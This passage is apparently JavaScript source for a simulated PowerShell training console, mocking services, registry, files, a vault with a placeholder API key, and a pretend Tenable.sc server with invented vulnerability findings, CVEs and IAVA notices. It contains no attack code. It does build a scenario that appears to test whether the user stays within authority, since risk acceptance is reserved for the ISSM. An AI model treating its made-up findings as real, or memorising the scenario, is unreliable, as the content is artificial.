    var self = this, names = toArr(b.get('Name', 0) || []).map(toStr), start = b.get('StartupType'), status = b.get('Status');
    flat(input || []).forEach(function (x) { if (x && x.__type === 'Service') names.push(x.Name); });
    if (!names.length) throw new PSError('Set-Service : Cannot process command because of one or more missing mandatory parameters: Name.');
    if (start !== undefined) {
      var st = toStr(start), ok = ['Automatic', 'Manual', 'Disabled', 'AutomaticDelayedStart', 'Boot', 'System'];
      var m = ok.filter(function (x) { return x.toLowerCase() === st.toLowerCase(); })[0];
      if (!m) throw new PSError("Set-Service : Cannot bind parameter 'StartupType'. Cannot convert value \"" + st + "\" to type \"System.ServiceProcess.ServiceStartMode\". Specify one of the following enumerator names and try again: Boot, System, Automatic, Manual, Disabled, AutomaticDelayedStart");
      start = m === 'AutomaticDelayedStart' ? 'Automatic' : m;
    }
    var res = eachHost(this, b, 'Set-Service', function (h) {
      var out = [];
      names.forEach(function (n) {
        var s = self.services.filter(function (x) { return x.Name.toLowerCase() === n.toLowerCase() || x.DisplayName.toLowerCase() === n.toLowerCase(); })[0];
        if (!s) { self.nonTerm("Set-Service : Service " + n + " was not found on computer '" + (b.has('ComputerName') ? h : '.') + "'."); return; }
        if (b.sw('WhatIf')) { self.emitText('What if: Performing the operation "Set-Service" on target "' + s.DisplayName + ' (' + s.Name + ')".', 'out'); return; }
        if (start !== undefined) s.StartType = start;
        if (status !== undefined) {
          var want = toStr(status).toLowerCase();
          if (want === 'running') { if (s.StartType === 'Disabled') throw new PSError("Set-Service : Service '" + s.DisplayName + " (" + s.Name + ")' cannot be started due to the following error: Cannot start service " + s.Name + " on computer '" + (b.has('ComputerName') ? h : '.') + "'. (Its startup type is Disabled.)"); s.Status = 'Running'; s.CanStop = true; }
          else if (want === 'stopped') { s.Status = 'Stopped'; s.CanStop = false; }
        }
        out.push(s);
      });
      return out;
    });
    return b.sw('PassThru') ? res : [];
  }, { examples: ["Set-Service -Name RemoteRegistry -StartupType Manual", "Set-Service -Name RemoteRegistry -StartupType Automatic -Status Running -ComputerName LAB-WEB02"] });
  ['start-service', 'restart-service'].forEach(function (cn) {
    var base = COMMANDS[cn].impl;
    COMMANDS[cn].impl = function (b, input, ctx) {
      var self = this, names = toArr(b.get('Name', 0) || []).map(toStr).concat(flat(input || []).filter(function (x) { return x && x.__type === 'Service'; }).map(function (x) { return x.Name; }));
      if (!b.sw('WhatIf')) names.forEach(function (n) {
        var s = self.services.filter(function (x) { return x.Name.toLowerCase() === n.toLowerCase(); })[0];
        if (s && s.StartType === 'Disabled') throw new PSError((cn === 'start-service' ? 'Start-Service' : 'Restart-Service') + " : Service '" + s.DisplayName + " (" + s.Name + ")' cannot be started due to the following error: Cannot start service " + s.Name + " on computer '.'. (Its startup type is Disabled: change it with Set-Service first.)");
      });
      return base.call(this, b, input, ctx);
    };
  });
  var _hostSvcGetAC = Object.getOwnPropertyDescriptor(Session.prototype, 'services');
  Object.defineProperty(Session.prototype, 'services', {
    configurable: true,
    get: function () {
      var list = _hostSvcGetAC.get.call(this), h = curHost(this);
      if (!list.__acas) {
        var rr = list.filter(function (x) { return x.Name === 'RemoteRegistry'; })[0];
        if (rr) { if (h === 'LAB-WEB02') { rr.Status = 'Stopped'; rr.StartType = 'Disabled'; rr.CanStop = false; } else { rr.Status = 'Running'; rr.StartType = 'Automatic'; rr.CanStop = true; } }
        Object.defineProperty(list, '__acas', { value: true, enumerable: false });
      }
      return list;
    },
    set: function (v) { _hostSvcGetAC.set.call(this, v); }
  });

  // ---- registry: SCHANNEL settings, and two programs' uninstall entries ----
  var AC_UNINST = 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall';
  var AC_SCH = 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\SCHANNEL';
  var _registryAC = Session.prototype.registry;
  Session.prototype.registry = function () {
    var r = _registryAC.call(this), h = curHost(this);
    if (!r.__acas) {
      Object.defineProperty(r, '__acas', { value: true, enumerable: false });
      function key(p, vals) { if (!r[p.toLowerCase()]) r[p.toLowerCase()] = { path: p, values: vals || [] }; }
      key(AC_UNINST); key(AC_SCH); key(AC_SCH + '\\Protocols'); key(AC_SCH + '\\Ciphers');
      if (h === 'LAB-WEB01' || h === 'LAB-WEB02')
        key(AC_UNINST + '\\LabZip', [['DisplayName', 'LabZip 22.01 (x64)', 'String'], ['DisplayVersion', '22.01', 'String'], ['Publisher', 'Lab Tools', 'String'], ['InstallLocation', 'C:\\Program Files\\LabZip\\', 'String'], ['UninstallString', '"C:\\Program Files\\LabZip\\labzip-uninstall.exe" /S', 'String']]);
      if (h === 'LAB-SQL01')
        key(AC_UNINST + '\\LabReader', [['DisplayName', 'LabReader 1.4.2', 'String'], ['DisplayVersion', '1.4.2', 'String'], ['Publisher', 'Lab Tools', 'String'], ['InstallLocation', 'C:\\Program Files\\LabReader\\', 'String'], ['UninstallString', '"C:\\Program Files\\LabReader\\uninstall.exe" /S', 'String']]);
    }
    return r;
  };
  function acRegVal(session, host, path, name) {
    return withHost(session, host, function () { var k = session.registry()[path.toLowerCase()]; if (!k) return undefined; var v = k.values.filter(function (x) { return x[0].toLowerCase() === name.toLowerCase(); })[0]; return v ? v[1] : undefined; });
  }
  function acRegKey(session, host, path) { return withHost(session, host, function () { return !!session.registry()[path.toLowerCase()]; }); }

  // ---- files: the ACAS folder, LabZip on both web servers ----
  var _makeFsAC = makeFs;
  makeFs = function () {
    var fs = _makeFsAC();
    function dir(p, age) { if (!fs[p.toLowerCase()]) fs[p.toLowerCase()] = { type: 'dir', path: p, mtime: daysAgo(age || 10, 9), ctime: daysAgo(200, 9) }; }
    function file(p, content, age, size) { var d = daysAgo(age === undefined ? 1 : age, 14); fs[p.toLowerCase()] = { type: 'file', path: p, content: content || '', mtime: d, ctime: d, size: size }; }
    ['C:\\Lab\\ACAS', 'C:\\Lab\\ACAS\\Requests', 'C:\\Lab\\ACAS\\Notices', 'C:\\Lab\\ACAS\\Notes', 'C:\\Lab\\ACAS\\Exports', 'C:\\Program Files', 'C:\\Program Files\\LabZip',
      '\\\\LAB-WEB02\\C$\\Program Files', '\\\\LAB-WEB02\\C$\\Program Files\\LabZip', '\\\\LAB-SQL01\\C$\\Program Files'].forEach(function (d) { dir(d, 60); });
    ['C:\\Program Files\\LabZip', '\\\\LAB-WEB02\\C$\\Program Files\\LabZip'].forEach(function (p) {
      file(p + '\\labzip.exe', 'MZ (pretend program)', 400, 1482752); file(p + '\\labzip.dll', 'MZ (pretend library)', 400, 2207744); file(p + '\\labzip-uninstall.exe', 'MZ (pretend uninstaller)', 400, 98304);
    });
    file('C:\\Lab\\ACAS\\README.txt', 'Lab ACAS (Tenable.sc) for the course\r\n\r\nWeb console:  https://lab-acas\r\nREST API:     https://lab-acas/rest/\r\nAPI key:      in the vault as LabAcasApiKey. Send it in an x-apikey header:\r\n              $headers = @{ \'x-apikey\' = (Get-Secret -Name LabAcasApiKey -AsPlainText) }\r\nYour account: lab.test (role: Security Analyst, group: Lab Servers)\r\nRisk acceptance: only the ISSM approves it and creates accept risk rules, even though\r\n              your role has the permission. Save requests in C:\\Lab\\ACAS\\Requests\r\n              (Day 13); the lab ISSM (lab.issm) reviews them.\r\n\r\nEverything here is made up for the course: servers, findings, plugin IDs above 900000, CVEs, IAVAs and scores.\r\n', 20);
    file('C:\\Lab\\ACAS\\inventory.csv', 'Name,Role,Owner,Notes\r\nLAB-WEB01,Web (LabApp),Web team,\r\nLAB-WEB02,Web (LabApp),Web team,\r\nLAB-SQL01,SQL Server,Database team,Rebuilt last month\r\n', 12);
    file('C:\\Lab\\ACAS\\Notes\\labzip-owner.txt', 'From: LabReports app owner\r\nSubject: RE: LabZip on the web servers\r\n\r\nLAB-WEB02: nothing uses LabZip there. Remove it whenever you like.\r\nLAB-WEB01: the nightly LabReports export still calls labzip.exe. Version 2.5 of LabReports drops it,\r\nand that ships in about 4 weeks. Please leave LabZip on LAB-WEB01 until then.\r\n', 1);
    file('C:\\Lab\\ACAS\\Notices\\IAVA-2026-A-0907.txt', 'LAB NOTICE (made up for the course, not a real IAVM)\r\n\r\nIAVA:        2026-A-0907\r\nTitle:       LabZip remote code execution\r\nAffects:     LabZip versions before 24.07\r\nFix:         update to 24.07 or later, or remove LabZip where it is not needed\r\nPlugin:      900230 (LabZip < 24.07 Remote Code Execution)\r\nRelease:     ' + daysAgo(1).toDateString() + '\r\nAcknowledge: 5 days after release\r\nComply by:   21 days after release, or have an approved POA&M\r\n', 1);
    file('C:\\Lab\\ACAS\\Notices\\IAVA-2026-A-0901.txt', 'LAB NOTICE (made up for the course, not a real IAVM)\r\n\r\nIAVA:        2026-A-0901\r\nTitle:       Windows Server 2022 security update\r\nAffects:     Windows Server 2022 without KB5035857\r\nFix:         install KB5035857 or a later cumulative update\r\nPlugin:      900101\r\nRelease:     ' + daysAgo(30).toDateString() + '\r\nComply by:   21 days after release\r\n', 30);
    return fs;
  };
  def('labzip-uninstall', 'The LabZip uninstaller (C:\\Program Files\\LabZip\\labzip-uninstall.exe). /S removes LabZip without asking.', function (b) {
    var h = curHost(this), base = h === COMPUTER ? 'C:\\Program Files\\LabZip' : '\\\\' + h + '\\C$\\Program Files\\LabZip', self = this;
    if (!this.fs[base.toLowerCase() + '\\labzip-uninstall.exe']) throw new PSError("The term 'labzip-uninstall' is not recognized as the name of a cmdlet, function, script file, or operable program. (LabZip isn't installed on " + h + '.)');
    var args = b.pos.map(function (p) { return toStr(self.evalExpr(p)); }).join(' ');
    if (!/\/s\b/i.test(args)) return ['LabZip Setup: Remove LabZip 22.01 from this computer? (The practice console can\'t click buttons: add /S to remove it silently.)'];
    Object.keys(this.fs).forEach(function (k) { if (k === base.toLowerCase() || k.indexOf(base.toLowerCase() + '\\') === 0) delete self.fs[k]; });
    withHost(this, h, function () { delete self.registry()[(AC_UNINST + '\\LabZip').toLowerCase()]; });
    this.vars['lastexitcode'] = 0;
    return [];
  }, { app: true });

  // ---- vault: the ACAS API key ----
  var _vaultAC = Session.prototype.vault;
  Session.prototype.vault = function () {
    var v = _vaultAC.call(this);
    if (!v.labacasapikey) v.labacasapikey = { Name: 'LabAcasApiKey', Type: 'SecureString', value: secure('accesskey=lab-access-not-real; secretkey=lab-secret-not-real'), Metadata: 'Your lab Tenable.sc API keys (send as the x-apikey header)' };
    return v;
  };

  // ---- the findings a scan reports for one server, from its state now ----
  var ACAS_IP = { 'LAB-WEB01': '10.10.20.21', 'LAB-WEB02': '10.10.20.22', 'LAB-SQL01': '10.10.20.31' };
  function hostOfIp(ip) { for (var h in ACAS_IP) if (ACAS_IP[h] === ip) return h; return null; }
  function hostOfName(n) { n = toStr(n).toUpperCase().split('.')[0]; return ACAS_IP[n] ? n : null; }
  var AC_SEV = ['Info', 'Low', 'Medium', 'High', 'Critical'];
  var AC_SEVDESC = ['Informative', 'Low Severity', 'Medium Severity', 'High Severity', 'Critical Severity'];
  var AC_PLUGINS = {
    '19506': { name: 'Nessus Scan Information', family: 'Settings', sev: 0, synopsis: 'This plugin displays information about the Nessus scan.', solution: 'n/a' },
    '10394': { name: 'Microsoft Windows SMB Log In Possible', family: 'Windows', sev: 0, synopsis: 'It was possible to log into the remote host.', solution: 'n/a' },
    '26917': { name: 'Microsoft Windows SMB Registry : Nessus Cannot Access the Windows Registry', family: 'Windows', sev: 0, synopsis: 'Nessus is not able to access the remote Windows Registry.', solution: 'Make sure the Remote Registry service is running on the host (Manual or Automatic, not Disabled), that the scan account has administrator rights, and that a firewall is not blocking it.' },
    '21745': { name: 'OS Security Patch Assessment Failed', family: 'Settings', sev: 0, synopsis: 'Errors prevented OS Security Patch Assessment.', solution: 'Fix the problems listed in the output, then scan again.' },
    '117887': { name: 'OS Security Patch Assessment Available', family: 'Settings', sev: 0, synopsis: 'Nessus was able to log in to the remote host using the provided credentials and enumerate OS security patch levels.', solution: 'n/a' },
    '104743': { name: 'TLS Version 1.0 Protocol Detection', family: 'Service detection', sev: 2, cvss: '6.5', synopsis: 'The remote service encrypts traffic using an older version of TLS.', solution: 'Enable support for TLS 1.2 and 1.3, and disable support for TLS 1.0.' },
    '42873': { name: 'SSL Medium Strength Cipher Suites Supported (SWEET32)', family: 'General', sev: 3, cvss: '7.5', vpr: '6.1', cve: 'CVE-2016-2183', synopsis: 'The remote service supports the use of medium strength SSL ciphers.', solution: 'Reconfigure the affected application if possible to avoid use of medium strength ciphers (such as 3DES).' },
    '57582': { name: 'SSL Self-Signed Certificate', family: 'General', sev: 2, cvss: '6.5', synopsis: 'The SSL certificate chain for this service ends in an unrecognized self-signed certificate.', solution: 'Purchase or generate a proper SSL certificate for this service.' },
    '900101': { name: 'KB5035857: Windows Server 2022 Security Update (lab)', family: 'Windows : Microsoft Bulletins', sev: 4, cvss: '9.8', vpr: '9.0', exploit: 'Yes', cve: 'CVE-LAB-2026-0101', xref: 'IAVA #2026-A-0901', synopsis: 'The remote Windows host is missing security update KB5035857.', solution: 'Apply security update KB5035857 or a later cumulative update.' },
    '900230': { name: 'LabZip < 24.07 Remote Code Execution (lab)', family: 'Windows', sev: 3, cvss: '7.8', vpr: '7.4', exploit: 'Yes', cve: 'CVE-LAB-2026-0230', xref: 'IAVA #2026-A-0907', synopsis: 'An archive program on the remote host is affected by a remote code execution flaw.', solution: 'Upgrade LabZip to 24.07 or later, or remove it if it is not needed.' },
    '900301': { name: 'LabReader 1.x < 1.6 Remote Code Execution (lab)', family: 'Windows', sev: 3, cvss: '8.8', vpr: '6.7', exploit: 'No', cve: 'CVE-LAB-2026-0301', xref: 'IAVA #2026-A-0880', synopsis: 'A document reader on the remote host is affected by a remote code execution flaw.', solution: 'Upgrade LabReader to 1.6.0 or later.' },
    '21156': { name: 'Windows Compliance Checks', family: 'Windows Compliance Checks', sev: 0, synopsis: 'Compliance checks against a security benchmark (audit file).', solution: 'See the check for the required setting.' }
  };
  var AC_CHECKS = [
    { id: 'LABSTIG-0010', title: 'Machine inactivity limit must be 900 seconds or less', path: 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System', name: 'InactivityTimeoutSecs', want: '900 or less', test: function (v) { return v !== undefined && Number(v) > 0 && Number(v) <= 900; } },
    { id: 'LABSTIG-0020', title: 'Do not display last user name must be enabled', path: 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System', name: 'DontDisplayLastUserName', want: '1', test: function (v) { return Number(v) === 1; } },
    { id: 'LABSTIG-0030', title: 'The SMB 1.0 protocol must be removed', feature: true, want: 'FS-SMB1 not installed' }
  ];
  Session.prototype.acasCredentialed = function (h) {
    var self = this; return withHost(this, h, function () { var rr = self.services.filter(function (x) { return x.Name === 'RemoteRegistry'; })[0]; return !!(rr && rr.Status === 'Running'); });
  };
  Session.prototype.acasFindings = function (h, audit, when) {
    var self = this, cred = this.acasCredentialed(h), out = [], ip = ACAS_IP[h];
    function add(pid, port, proto, text, extra) { var f = { host: h, ip: ip, pluginID: pid, port: String(port), protocol: proto || 'TCP', pluginText: text }; if (extra) for (var k in extra) f[k] = extra[k]; out.push(f); }
    var t = when || new Date();
    var info = ['Information about this scan : ', '', 'Nessus version : 10.8.3', 'Scanner edition used : Nessus', 'Scan type : Normal',
      'Scan policy used : ' + (audit ? 'Lab - DISA STIG audit (Windows Server 2022)' : 'Lab - Basic Network Scan (credentialed)'), 'Scanner IP : 10.10.20.5', 'Port scanner(s) : nessus_syn_scanner',
      'Port range : default', 'Thorough tests : no', 'Experimental tests : no', 'Paranoia level : 1', 'Report verbosity : 1', 'Safe checks : yes',
      'Credentialed checks : ' + (cred ? "yes, as 'LAB\\svc-acas-scan' via SMB" : 'no'), 'Patch management checks : None',
      'Scan Start Date : ' + t.getFullYear() + '/' + (t.getMonth() + 1) + '/' + t.getDate() + ' ' + t.getHours() + ':' + ('0' + t.getMinutes()).slice(-2), 'Scan duration : ' + (cred ? 412 : 96) + ' sec'];
    add('19506', 0, 'TCP', info.join('\n'));
    add('10394', 445, 'TCP', "- The SMB tests will be done as 'LAB\\svc-acas-scan'/******");
    if (cred) add('117887', 0, 'TCP', 'OS Security Patch Assessment is available for this host.\n\n  Protocol : SMB\n  User     : LAB\\svc-acas-scan');
    else {
      add('26917', 445, 'TCP', 'Could not connect to the registry because:\nCould not connect to \\winreg');
      add('21745', 0, 'TCP', 'The following issues were reported :\n\n  - Protocol : SMB\n    Message  : Could not connect to the remote registry, so local checks could not run.');
    }
    if (h !== 'LAB-SQL01') {
      if (Number(acRegVal(this, h, AC_SCH + '\\Protocols\\TLS 1.0\\Server', 'Enabled')) !== 0 || acRegVal(this, h, AC_SCH + '\\Protocols\\TLS 1.0\\Server', 'Enabled') === undefined)
        add('104743', 443, 'TCP', 'TLSv1 is enabled and the server supports at least one cipher.');
      if (acRegVal(this, h, AC_SCH + '\\Ciphers\\Triple DES 168', 'Enabled') === undefined || Number(acRegVal(this, h, AC_SCH + '\\Ciphers\\Triple DES 168', 'Enabled')) !== 0)
        add('42873', 443, 'TCP', 'List of medium strength cipher suites supported by the remote server :\n\n  Medium Strength Ciphers (> 64-bit and < 112-bit key, or 3DES)\n\n    Name                          Code             KEX           Auth     Encryption             MAC\n    ----------------------        ----------       ---           ----     ---------------------  ---\n    DES-CBC3-SHA                  0x00, 0x0A       RSA           RSA      3DES-CBC(168)          SHA1');
    } else {
      add('57582', 1433, 'TCP', 'The following certificate was found at the top of the certificate\nchain sent by the remote host, but it is self-signed and not\nfound in the list of known certificate authorities :\n\n|-Subject : CN=SSL_Self_Signed_Fallback');
    }
    if (cred) {
      if (h === 'LAB-SQL01' && !withHost(this, h, function () { return KBS.filter(function (k) { return k[2] > 25; }).some(function (k) { return k[1] === 'KB5035857'; }); }))
        add('900101', 445, 'TCP', '\nThe remote host is missing one of the following rollup KBs :\n  - 5035857\n\n  - C:\\Windows\\system32\\ntoskrnl.exe has not been patched.\n    Remote version : 10.0.20348.2227\n    Should be      : 10.0.20348.2340');
      if (acRegKey(this, h, AC_UNINST + '\\LabZip'))
        add('900230', 445, 'TCP', '\n  Path              : C:\\Program Files\\LabZip\\\n  Installed version : 22.01\n  Fixed version     : 24.07');
      if (acRegKey(this, h, AC_UNINST + '\\LabReader'))
        add('900301', 445, 'TCP', '\n  Path              : C:\\Program Files\\LabReader\\\n  Installed version : 1.4.2\n  Fixed version     : 1.6.0\n\nNote: the version was read from the Uninstall registry entry.');
      if (audit) AC_CHECKS.forEach(function (c) {
        var pass, remote;
        if (c.feature) { var fs = self.featureSet(h); remote = (fs['fs-smb1'] || fs['smb1protocol']) ? 'FS-SMB1 installed' : 'FS-SMB1 not installed'; pass = remote === 'FS-SMB1 not installed'; }
        else { var v = acRegVal(self, h, c.path, c.name); remote = v === undefined ? 'not set' : String(v); pass = c.test(v); }
        add('21156', 0, 'TCP', '[' + (pass ? 'PASSED' : 'FAILED') + ']\n\n' + c.id + ': ' + c.title + '\n\nRemote value: ' + remote + '\nPolicy value: ' + c.want + (c.path ? '\n\nSetting: ' + c.path + '\\' + c.name : ''),
          { name: c.id + ': ' + c.title, sev: pass ? 0 : 3, check: c.id, passed: pass });
      });
    }
    return out;
  };

  // ---- the pretend Tenable.sc: assets, policies, scans and their results ----
  function epoch(d) { return Math.floor(d.getTime() / 1000); }
  Session.prototype.acas = function () {
    if (this._acas) return this._acas;
    var self = this, A = this._acas = { nextResult: 1206, nextScan: 34, nextAsset: 13, nextRule: 1, accept: [], recast: [] };
    A.assets = [
      { id: '11', name: 'Lab servers', description: 'Every lab server, by IP', type: 'static', definedIPs: '10.10.20.21,10.10.20.22,10.10.20.23' },
      { id: '12', name: 'Lab web servers', description: 'Web servers, by DNS name', type: 'dnsname', definedDNSNames: 'lab-web01.lab.local,lab-web02.lab.local' }
    ];
    A.policies = [
      { id: '21', name: 'Lab - Basic Network Scan (credentialed)', description: 'Full vulnerability scan with Windows credentials', policyTemplate: { name: 'Basic Network Scan' }, families: 'All plugin families', auditFiles: [] },
      { id: '22', name: 'Lab - Host Discovery', description: 'Finds live hosts and open ports. No vulnerability checks.', policyTemplate: { name: 'Host Discovery' }, families: 'Port scanners, Service detection', auditFiles: [] },
      { id: '23', name: 'Lab - DISA STIG audit (Windows Server 2022)', description: 'Compliance checks from a STIG audit file, with credentials', policyTemplate: { name: 'SCAP and OVAL Auditing' }, families: 'Policy Compliance, Windows Compliance Checks, Settings', auditFiles: [{ id: '7', name: 'Lab - Windows Server 2022 STIG (made-up checks)' }] }
    ];
    A.credentials = [{ id: '41', name: 'Lab SMB - svc-acas-scan', description: 'Windows domain account for credentialed scans', type: 'windows', authType: 'password', username: 'svc-acas-scan', domain: 'LAB' }];
    A.scans = [
      { id: '31', name: 'Lab servers - weekly credentialed', description: 'Every Saturday 02:00', policy: { id: '21' }, assets: [{ id: '11' }], ipList: '', credentials: [{ id: '41' }], schedule: { type: 'ical', repeatRule: 'FREQ=WEEKLY;INTERVAL=1;BYDAY=SA', start: 'TZID=America/New_York:20260103T020000' } },
      { id: '32', name: 'Lab servers - STIG audit', description: 'First Sunday of the month', policy: { id: '23' }, assets: [{ id: '11' }], ipList: '', credentials: [{ id: '41' }], schedule: { type: 'ical', repeatRule: 'FREQ=MONTHLY;BYDAY=1SU', start: 'TZID=America/New_York:20260104T030000' } },
      { id: '33', name: 'Lab - host discovery', description: 'On demand', policy: { id: '22' }, assets: [{ id: '11' }], ipList: '', credentials: [], schedule: { type: 'template' } }
    ];
    // History: SQL01 was at 10.10.20.23 until it was rebuilt 30 days ago; now it is 10.10.20.31.
    A.results = [];
    function past(id, scanId, days, hosts) {
      var when = daysAgo(days, 2), sc = A.scans.filter(function (s) { return s.id === scanId; })[0], audit = sc.policy.id === '23', f = [];
      hosts.forEach(function (h) {
        var orig = h, saved = {};
        if (h === 'LAB-WEB02x') h = 'LAB-WEB02';
        f = f.concat(self.acasFindings(h, audit, when).map(function (x) { if (orig === 'LAB-SQL01') x.ip = '10.10.20.23'; return x; }));
      });
      A.results.push({ id: String(id), name: sc.name, scanID: scanId, status: 'Completed', startTime: epoch(when), finishTime: epoch(when) + 1800, totalIPs: 3, scannedIPs: hosts.length, findings: f, hosts: hosts.slice() });
    }
    past(1095, '32', 38, ['LAB-WEB01', 'LAB-WEB02', 'LAB-SQL01']);
    past(1102, '31', 37, ['LAB-WEB01', 'LAB-WEB02', 'LAB-SQL01']);
    past(1150, '31', 16, ['LAB-WEB01', 'LAB-WEB02']);
    past(1170, '31', 9, ['LAB-WEB01', 'LAB-WEB02']);
    past(1188, '32', 7, ['LAB-WEB01', 'LAB-WEB02']);
    past(1205, '31', 2, ['LAB-WEB01', 'LAB-WEB02']);
    // first seen for the old findings
    A.firstSeen = {};
    var FIRST = { '104743': 210, '42873': 210, '57582': 300, '900101': 52, '900230': 75, '900301': 140, '26917': 44, '21745': 44 };
    A.results.forEach(function (r) { r.findings.forEach(function (f) { var k = f.host + '|' + f.pluginID + '|' + f.port + '|' + (f.check || ''); var d = FIRST[f.pluginID] ? epoch(daysAgo(FIRST[f.pluginID], 2)) : r.startTime; if (!A.firstSeen[k] || d < A.firstSeen[k]) A.firstSeen[k] = d; }); });
    return A;
  };
  function wrap(resp) { return { type: 'regular', response: resp, error_code: 0, error_msg: '', warnings: [], timestamp: Math.floor(Date.now() / 1000) }; }
  function pick(o, fields) {
    if (!fields) { var d = { id: o.id, name: o.name, description: o.description || '' }; return d; }
    var r = { id: o.id }; fields.split(',').forEach(function (f) { f = f.trim(); if (f && f !== 'id' && o[f] !== undefined) r[f] = o[f]; }); return r;
  }
  function resultPublic(r) {
    return { id: r.id, name: r.name, description: '', status: r.status, scan: { id: r.scanID }, startTime: String(r.startTime), finishTime: String(r.finishTime), totalIPs: String(r.totalIPs), scannedIPs: String(r.scannedIPs), importStatus: 'Finished', repository: { id: '1', name: 'Lab-Repo' } };
  }
  Session.prototype.acasRows = function (src, scanID) {
    var A = this.acas(), self = this, rows = [];
    function rowOf(f, r) {
      var p = AC_PLUGINS[f.pluginID], sev = f.sev !== undefined ? f.sev : p.sev, k = f.host + '|' + f.pluginID + '|' + f.port + '|' + (f.check || '');
      var rc = A.recast.filter(function (x) { return x.plugin.id === f.pluginID && x.hostValue === f.ip && (!x.port || x.port === f.port); })[0];
      if (rc) sev = Number(rc.newSeverity.id);
      if (!A.firstSeen[k]) A.firstSeen[k] = r.startTime;
      return { pluginID: f.pluginID, pluginName: f.name || p.name, severity: { id: String(sev), name: AC_SEV[sev], description: AC_SEVDESC[sev] }, ip: f.ip, dnsName: f.host.toLowerCase() + '.lab.local',
        netbiosName: 'LAB\\' + f.host, port: f.port, protocol: f.protocol, family: { id: '0', name: p.family, type: f.check ? 'compliance' : 'active' }, repository: { id: '1', name: 'Lab-Repo' },
        firstSeen: String(A.firstSeen[k]), lastSeen: String(r.startTime), exploitAvailable: p.exploit || 'No', vprScore: p.vpr || '', cvssV3BaseScore: p.cvss || '', cve: p.cve || '', xref: p.xref || '',
        synopsis: p.synopsis, solution: p.solution, pluginText: f.pluginText, recastRisk: rc ? '1' : '0', acceptRisk: '0', __host: f.host, __check: f.check };
    }
    if (src === 'individual') {
      var r = A.results.filter(function (x) { return x.id === String(scanID); })[0];
      if (!r) return null;
      return r.findings.map(function (f) { return rowOf(f, r); });
    }
    // cumulative: the newest vulnerability scan and the newest audit scan of each host
    var latest = {};
    A.results.forEach(function (r) {
      var audit = A.scans.filter(function (s) { return s.id === r.scanID; })[0].policy.id === '23';
      var byHost = {};
      r.findings.forEach(function (f) { (byHost[f.ip] = byHost[f.ip] || []).push(f); });
      Object.keys(byHost).forEach(function (ip) {
        var kv = ip + '|v', ka = ip + '|a';
        if (!latest[kv] || latest[kv].r.startTime <= r.startTime) latest[kv] = { r: r, f: byHost[ip].filter(function (x) { return !x.check; }) };
        if (audit && byHost[ip].some(function (x) { return x.check; }) && (!latest[ka] || latest[ka].r.startTime <= r.startTime)) latest[ka] = { r: r, f: byHost[ip].filter(function (x) { return x.check; }) };
      });
    });
    Object.keys(latest).sort().forEach(function (k) { latest[k].f.forEach(function (f) { rows.push(rowOf(f, latest[k].r)); }); });
    return rows;
  };
  function filterRows(rows, filters, A) {
    var accepted = 'notAccepted';
    (filters || []).forEach(function (f) {
      var name = toStr(f.filterName).toLowerCase(), op = toStr(f.operator || '='), val = f.value;
      if (val && typeof val === 'object' && !isArr(val)) val = val.id !== undefined ? val.id : val.name;
      val = toStr(val);
      var lc = val.toLowerCase();
      function range(field) {
        var m = /^(\d+):(\d+|all)$/.exec(val); if (!m) return;
        var now = Date.now() / 1000, lo = Number(m[1]), hi = m[2] === 'all' ? Infinity : Number(m[2]);
        rows = rows.filter(function (r) { var age = (now - Number(r[field])) / 86400; return age >= lo && age <= hi + 1; });
      }
      if (name === 'severity') { var want = val.split(','); rows = rows.filter(function (r) { return want.indexOf(r.severity.id) >= 0; }); }
      else if (name === 'pluginid') { var ids = val.split(',').map(function (x) { return x.trim(); }); rows = rows.filter(function (r) { return op === '!=' ? ids.indexOf(r.pluginID) < 0 : ids.indexOf(r.pluginID) >= 0; }); }
      else if (name === 'ip') { var ips = val.split(',').map(function (x) { return x.trim(); }); rows = rows.filter(function (r) { return ips.indexOf(r.ip) >= 0; }); }
      else if (name === 'dnsname') rows = rows.filter(function (r) { return op === '=' && !/\*/.test(val) ? r.dnsName === lc || r.dnsName.split('.')[0] === lc : r.dnsName.indexOf(lc.replace(/\*/g, '')) >= 0; });
      else if (name === 'pluginname') rows = rows.filter(function (r) { return r.pluginName.toLowerCase().indexOf(lc) >= 0; });
      else if (name === 'pluginoutput' || name === 'plugintext') rows = rows.filter(function (r) { return r.pluginText.toLowerCase().indexOf(lc) >= 0; });
      else if (name === 'family') rows = rows.filter(function (r) { return r.family.name.toLowerCase().indexOf(lc) >= 0; });
      else if (name === 'xref') rows = rows.filter(function (r) { return r.xref.toLowerCase().replace(/[#:|\s]/g, '').indexOf(lc.replace(/[#:|\s]/g, '')) >= 0; });
      else if (name === 'cveid' || name === 'cve') rows = rows.filter(function (r) { return r.cve.toLowerCase().indexOf(lc) >= 0; });
      else if (name === 'exploitavailable') rows = rows.filter(function (r) { return (r.exploitAvailable === 'Yes') === (lc === 'true' || lc === 'yes'); });
      else if (name === 'lastseen') range('lastSeen');
      else if (name === 'firstseen') range('firstSeen');
      else if (name === 'acceptriskstatus') accepted = val;
      else if (name === 'repository' || name === 'pluginType'.toLowerCase()) { }
      else throw new Error('filter:' + f.filterName);
    });
    var isAcc = function (r) { return A.accept.some(function (x) { return x.plugin.id === r.pluginID && x.hostValue === r.ip && (!x.port || x.port === r.port); }); };
    rows.forEach(function (r) { if (isAcc(r)) r.acceptRisk = '1'; });
    if (accepted === 'accepted') rows = rows.filter(isAcc); else if (accepted !== 'all') rows = rows.filter(function (r) { return !isAcc(r); });
    return rows;
  }
  function stripRow(r) { var o = {}; Object.keys(r).forEach(function (k) { if (k.indexOf('__') !== 0) o[k] = r[k]; }); return o; }
  Session.prototype.acasCall = function (b, cmdName) {
    var uri = toStr(b.get('Uri', 0)), method = toStr(b.get('Method') || 'GET').toUpperCase(), self = this;
    var m = /^https?:\/\/lab-acas(\.lab\.local)?(:\d+)?(\/[^?#]*)?(\?[^#]*)?$/i.exec(uri);
    if (!m) throw new PSError(cmdName + ' : Invalid URI: The hostname could not be parsed.');
    var path = (m[3] || '/').replace(/\/+$/, ''), q = {};
    (m[4] || '').replace(/^\?/, '').split('&').forEach(function (kv) { if (!kv) return; var i = kv.indexOf('='); q[decodeURIComponent(kv.substr(0, i < 0 ? kv.length : i)).toLowerCase()] = i < 0 ? '' : decodeURIComponent(kv.substr(i + 1).replace(/\+/g, ' ')); });
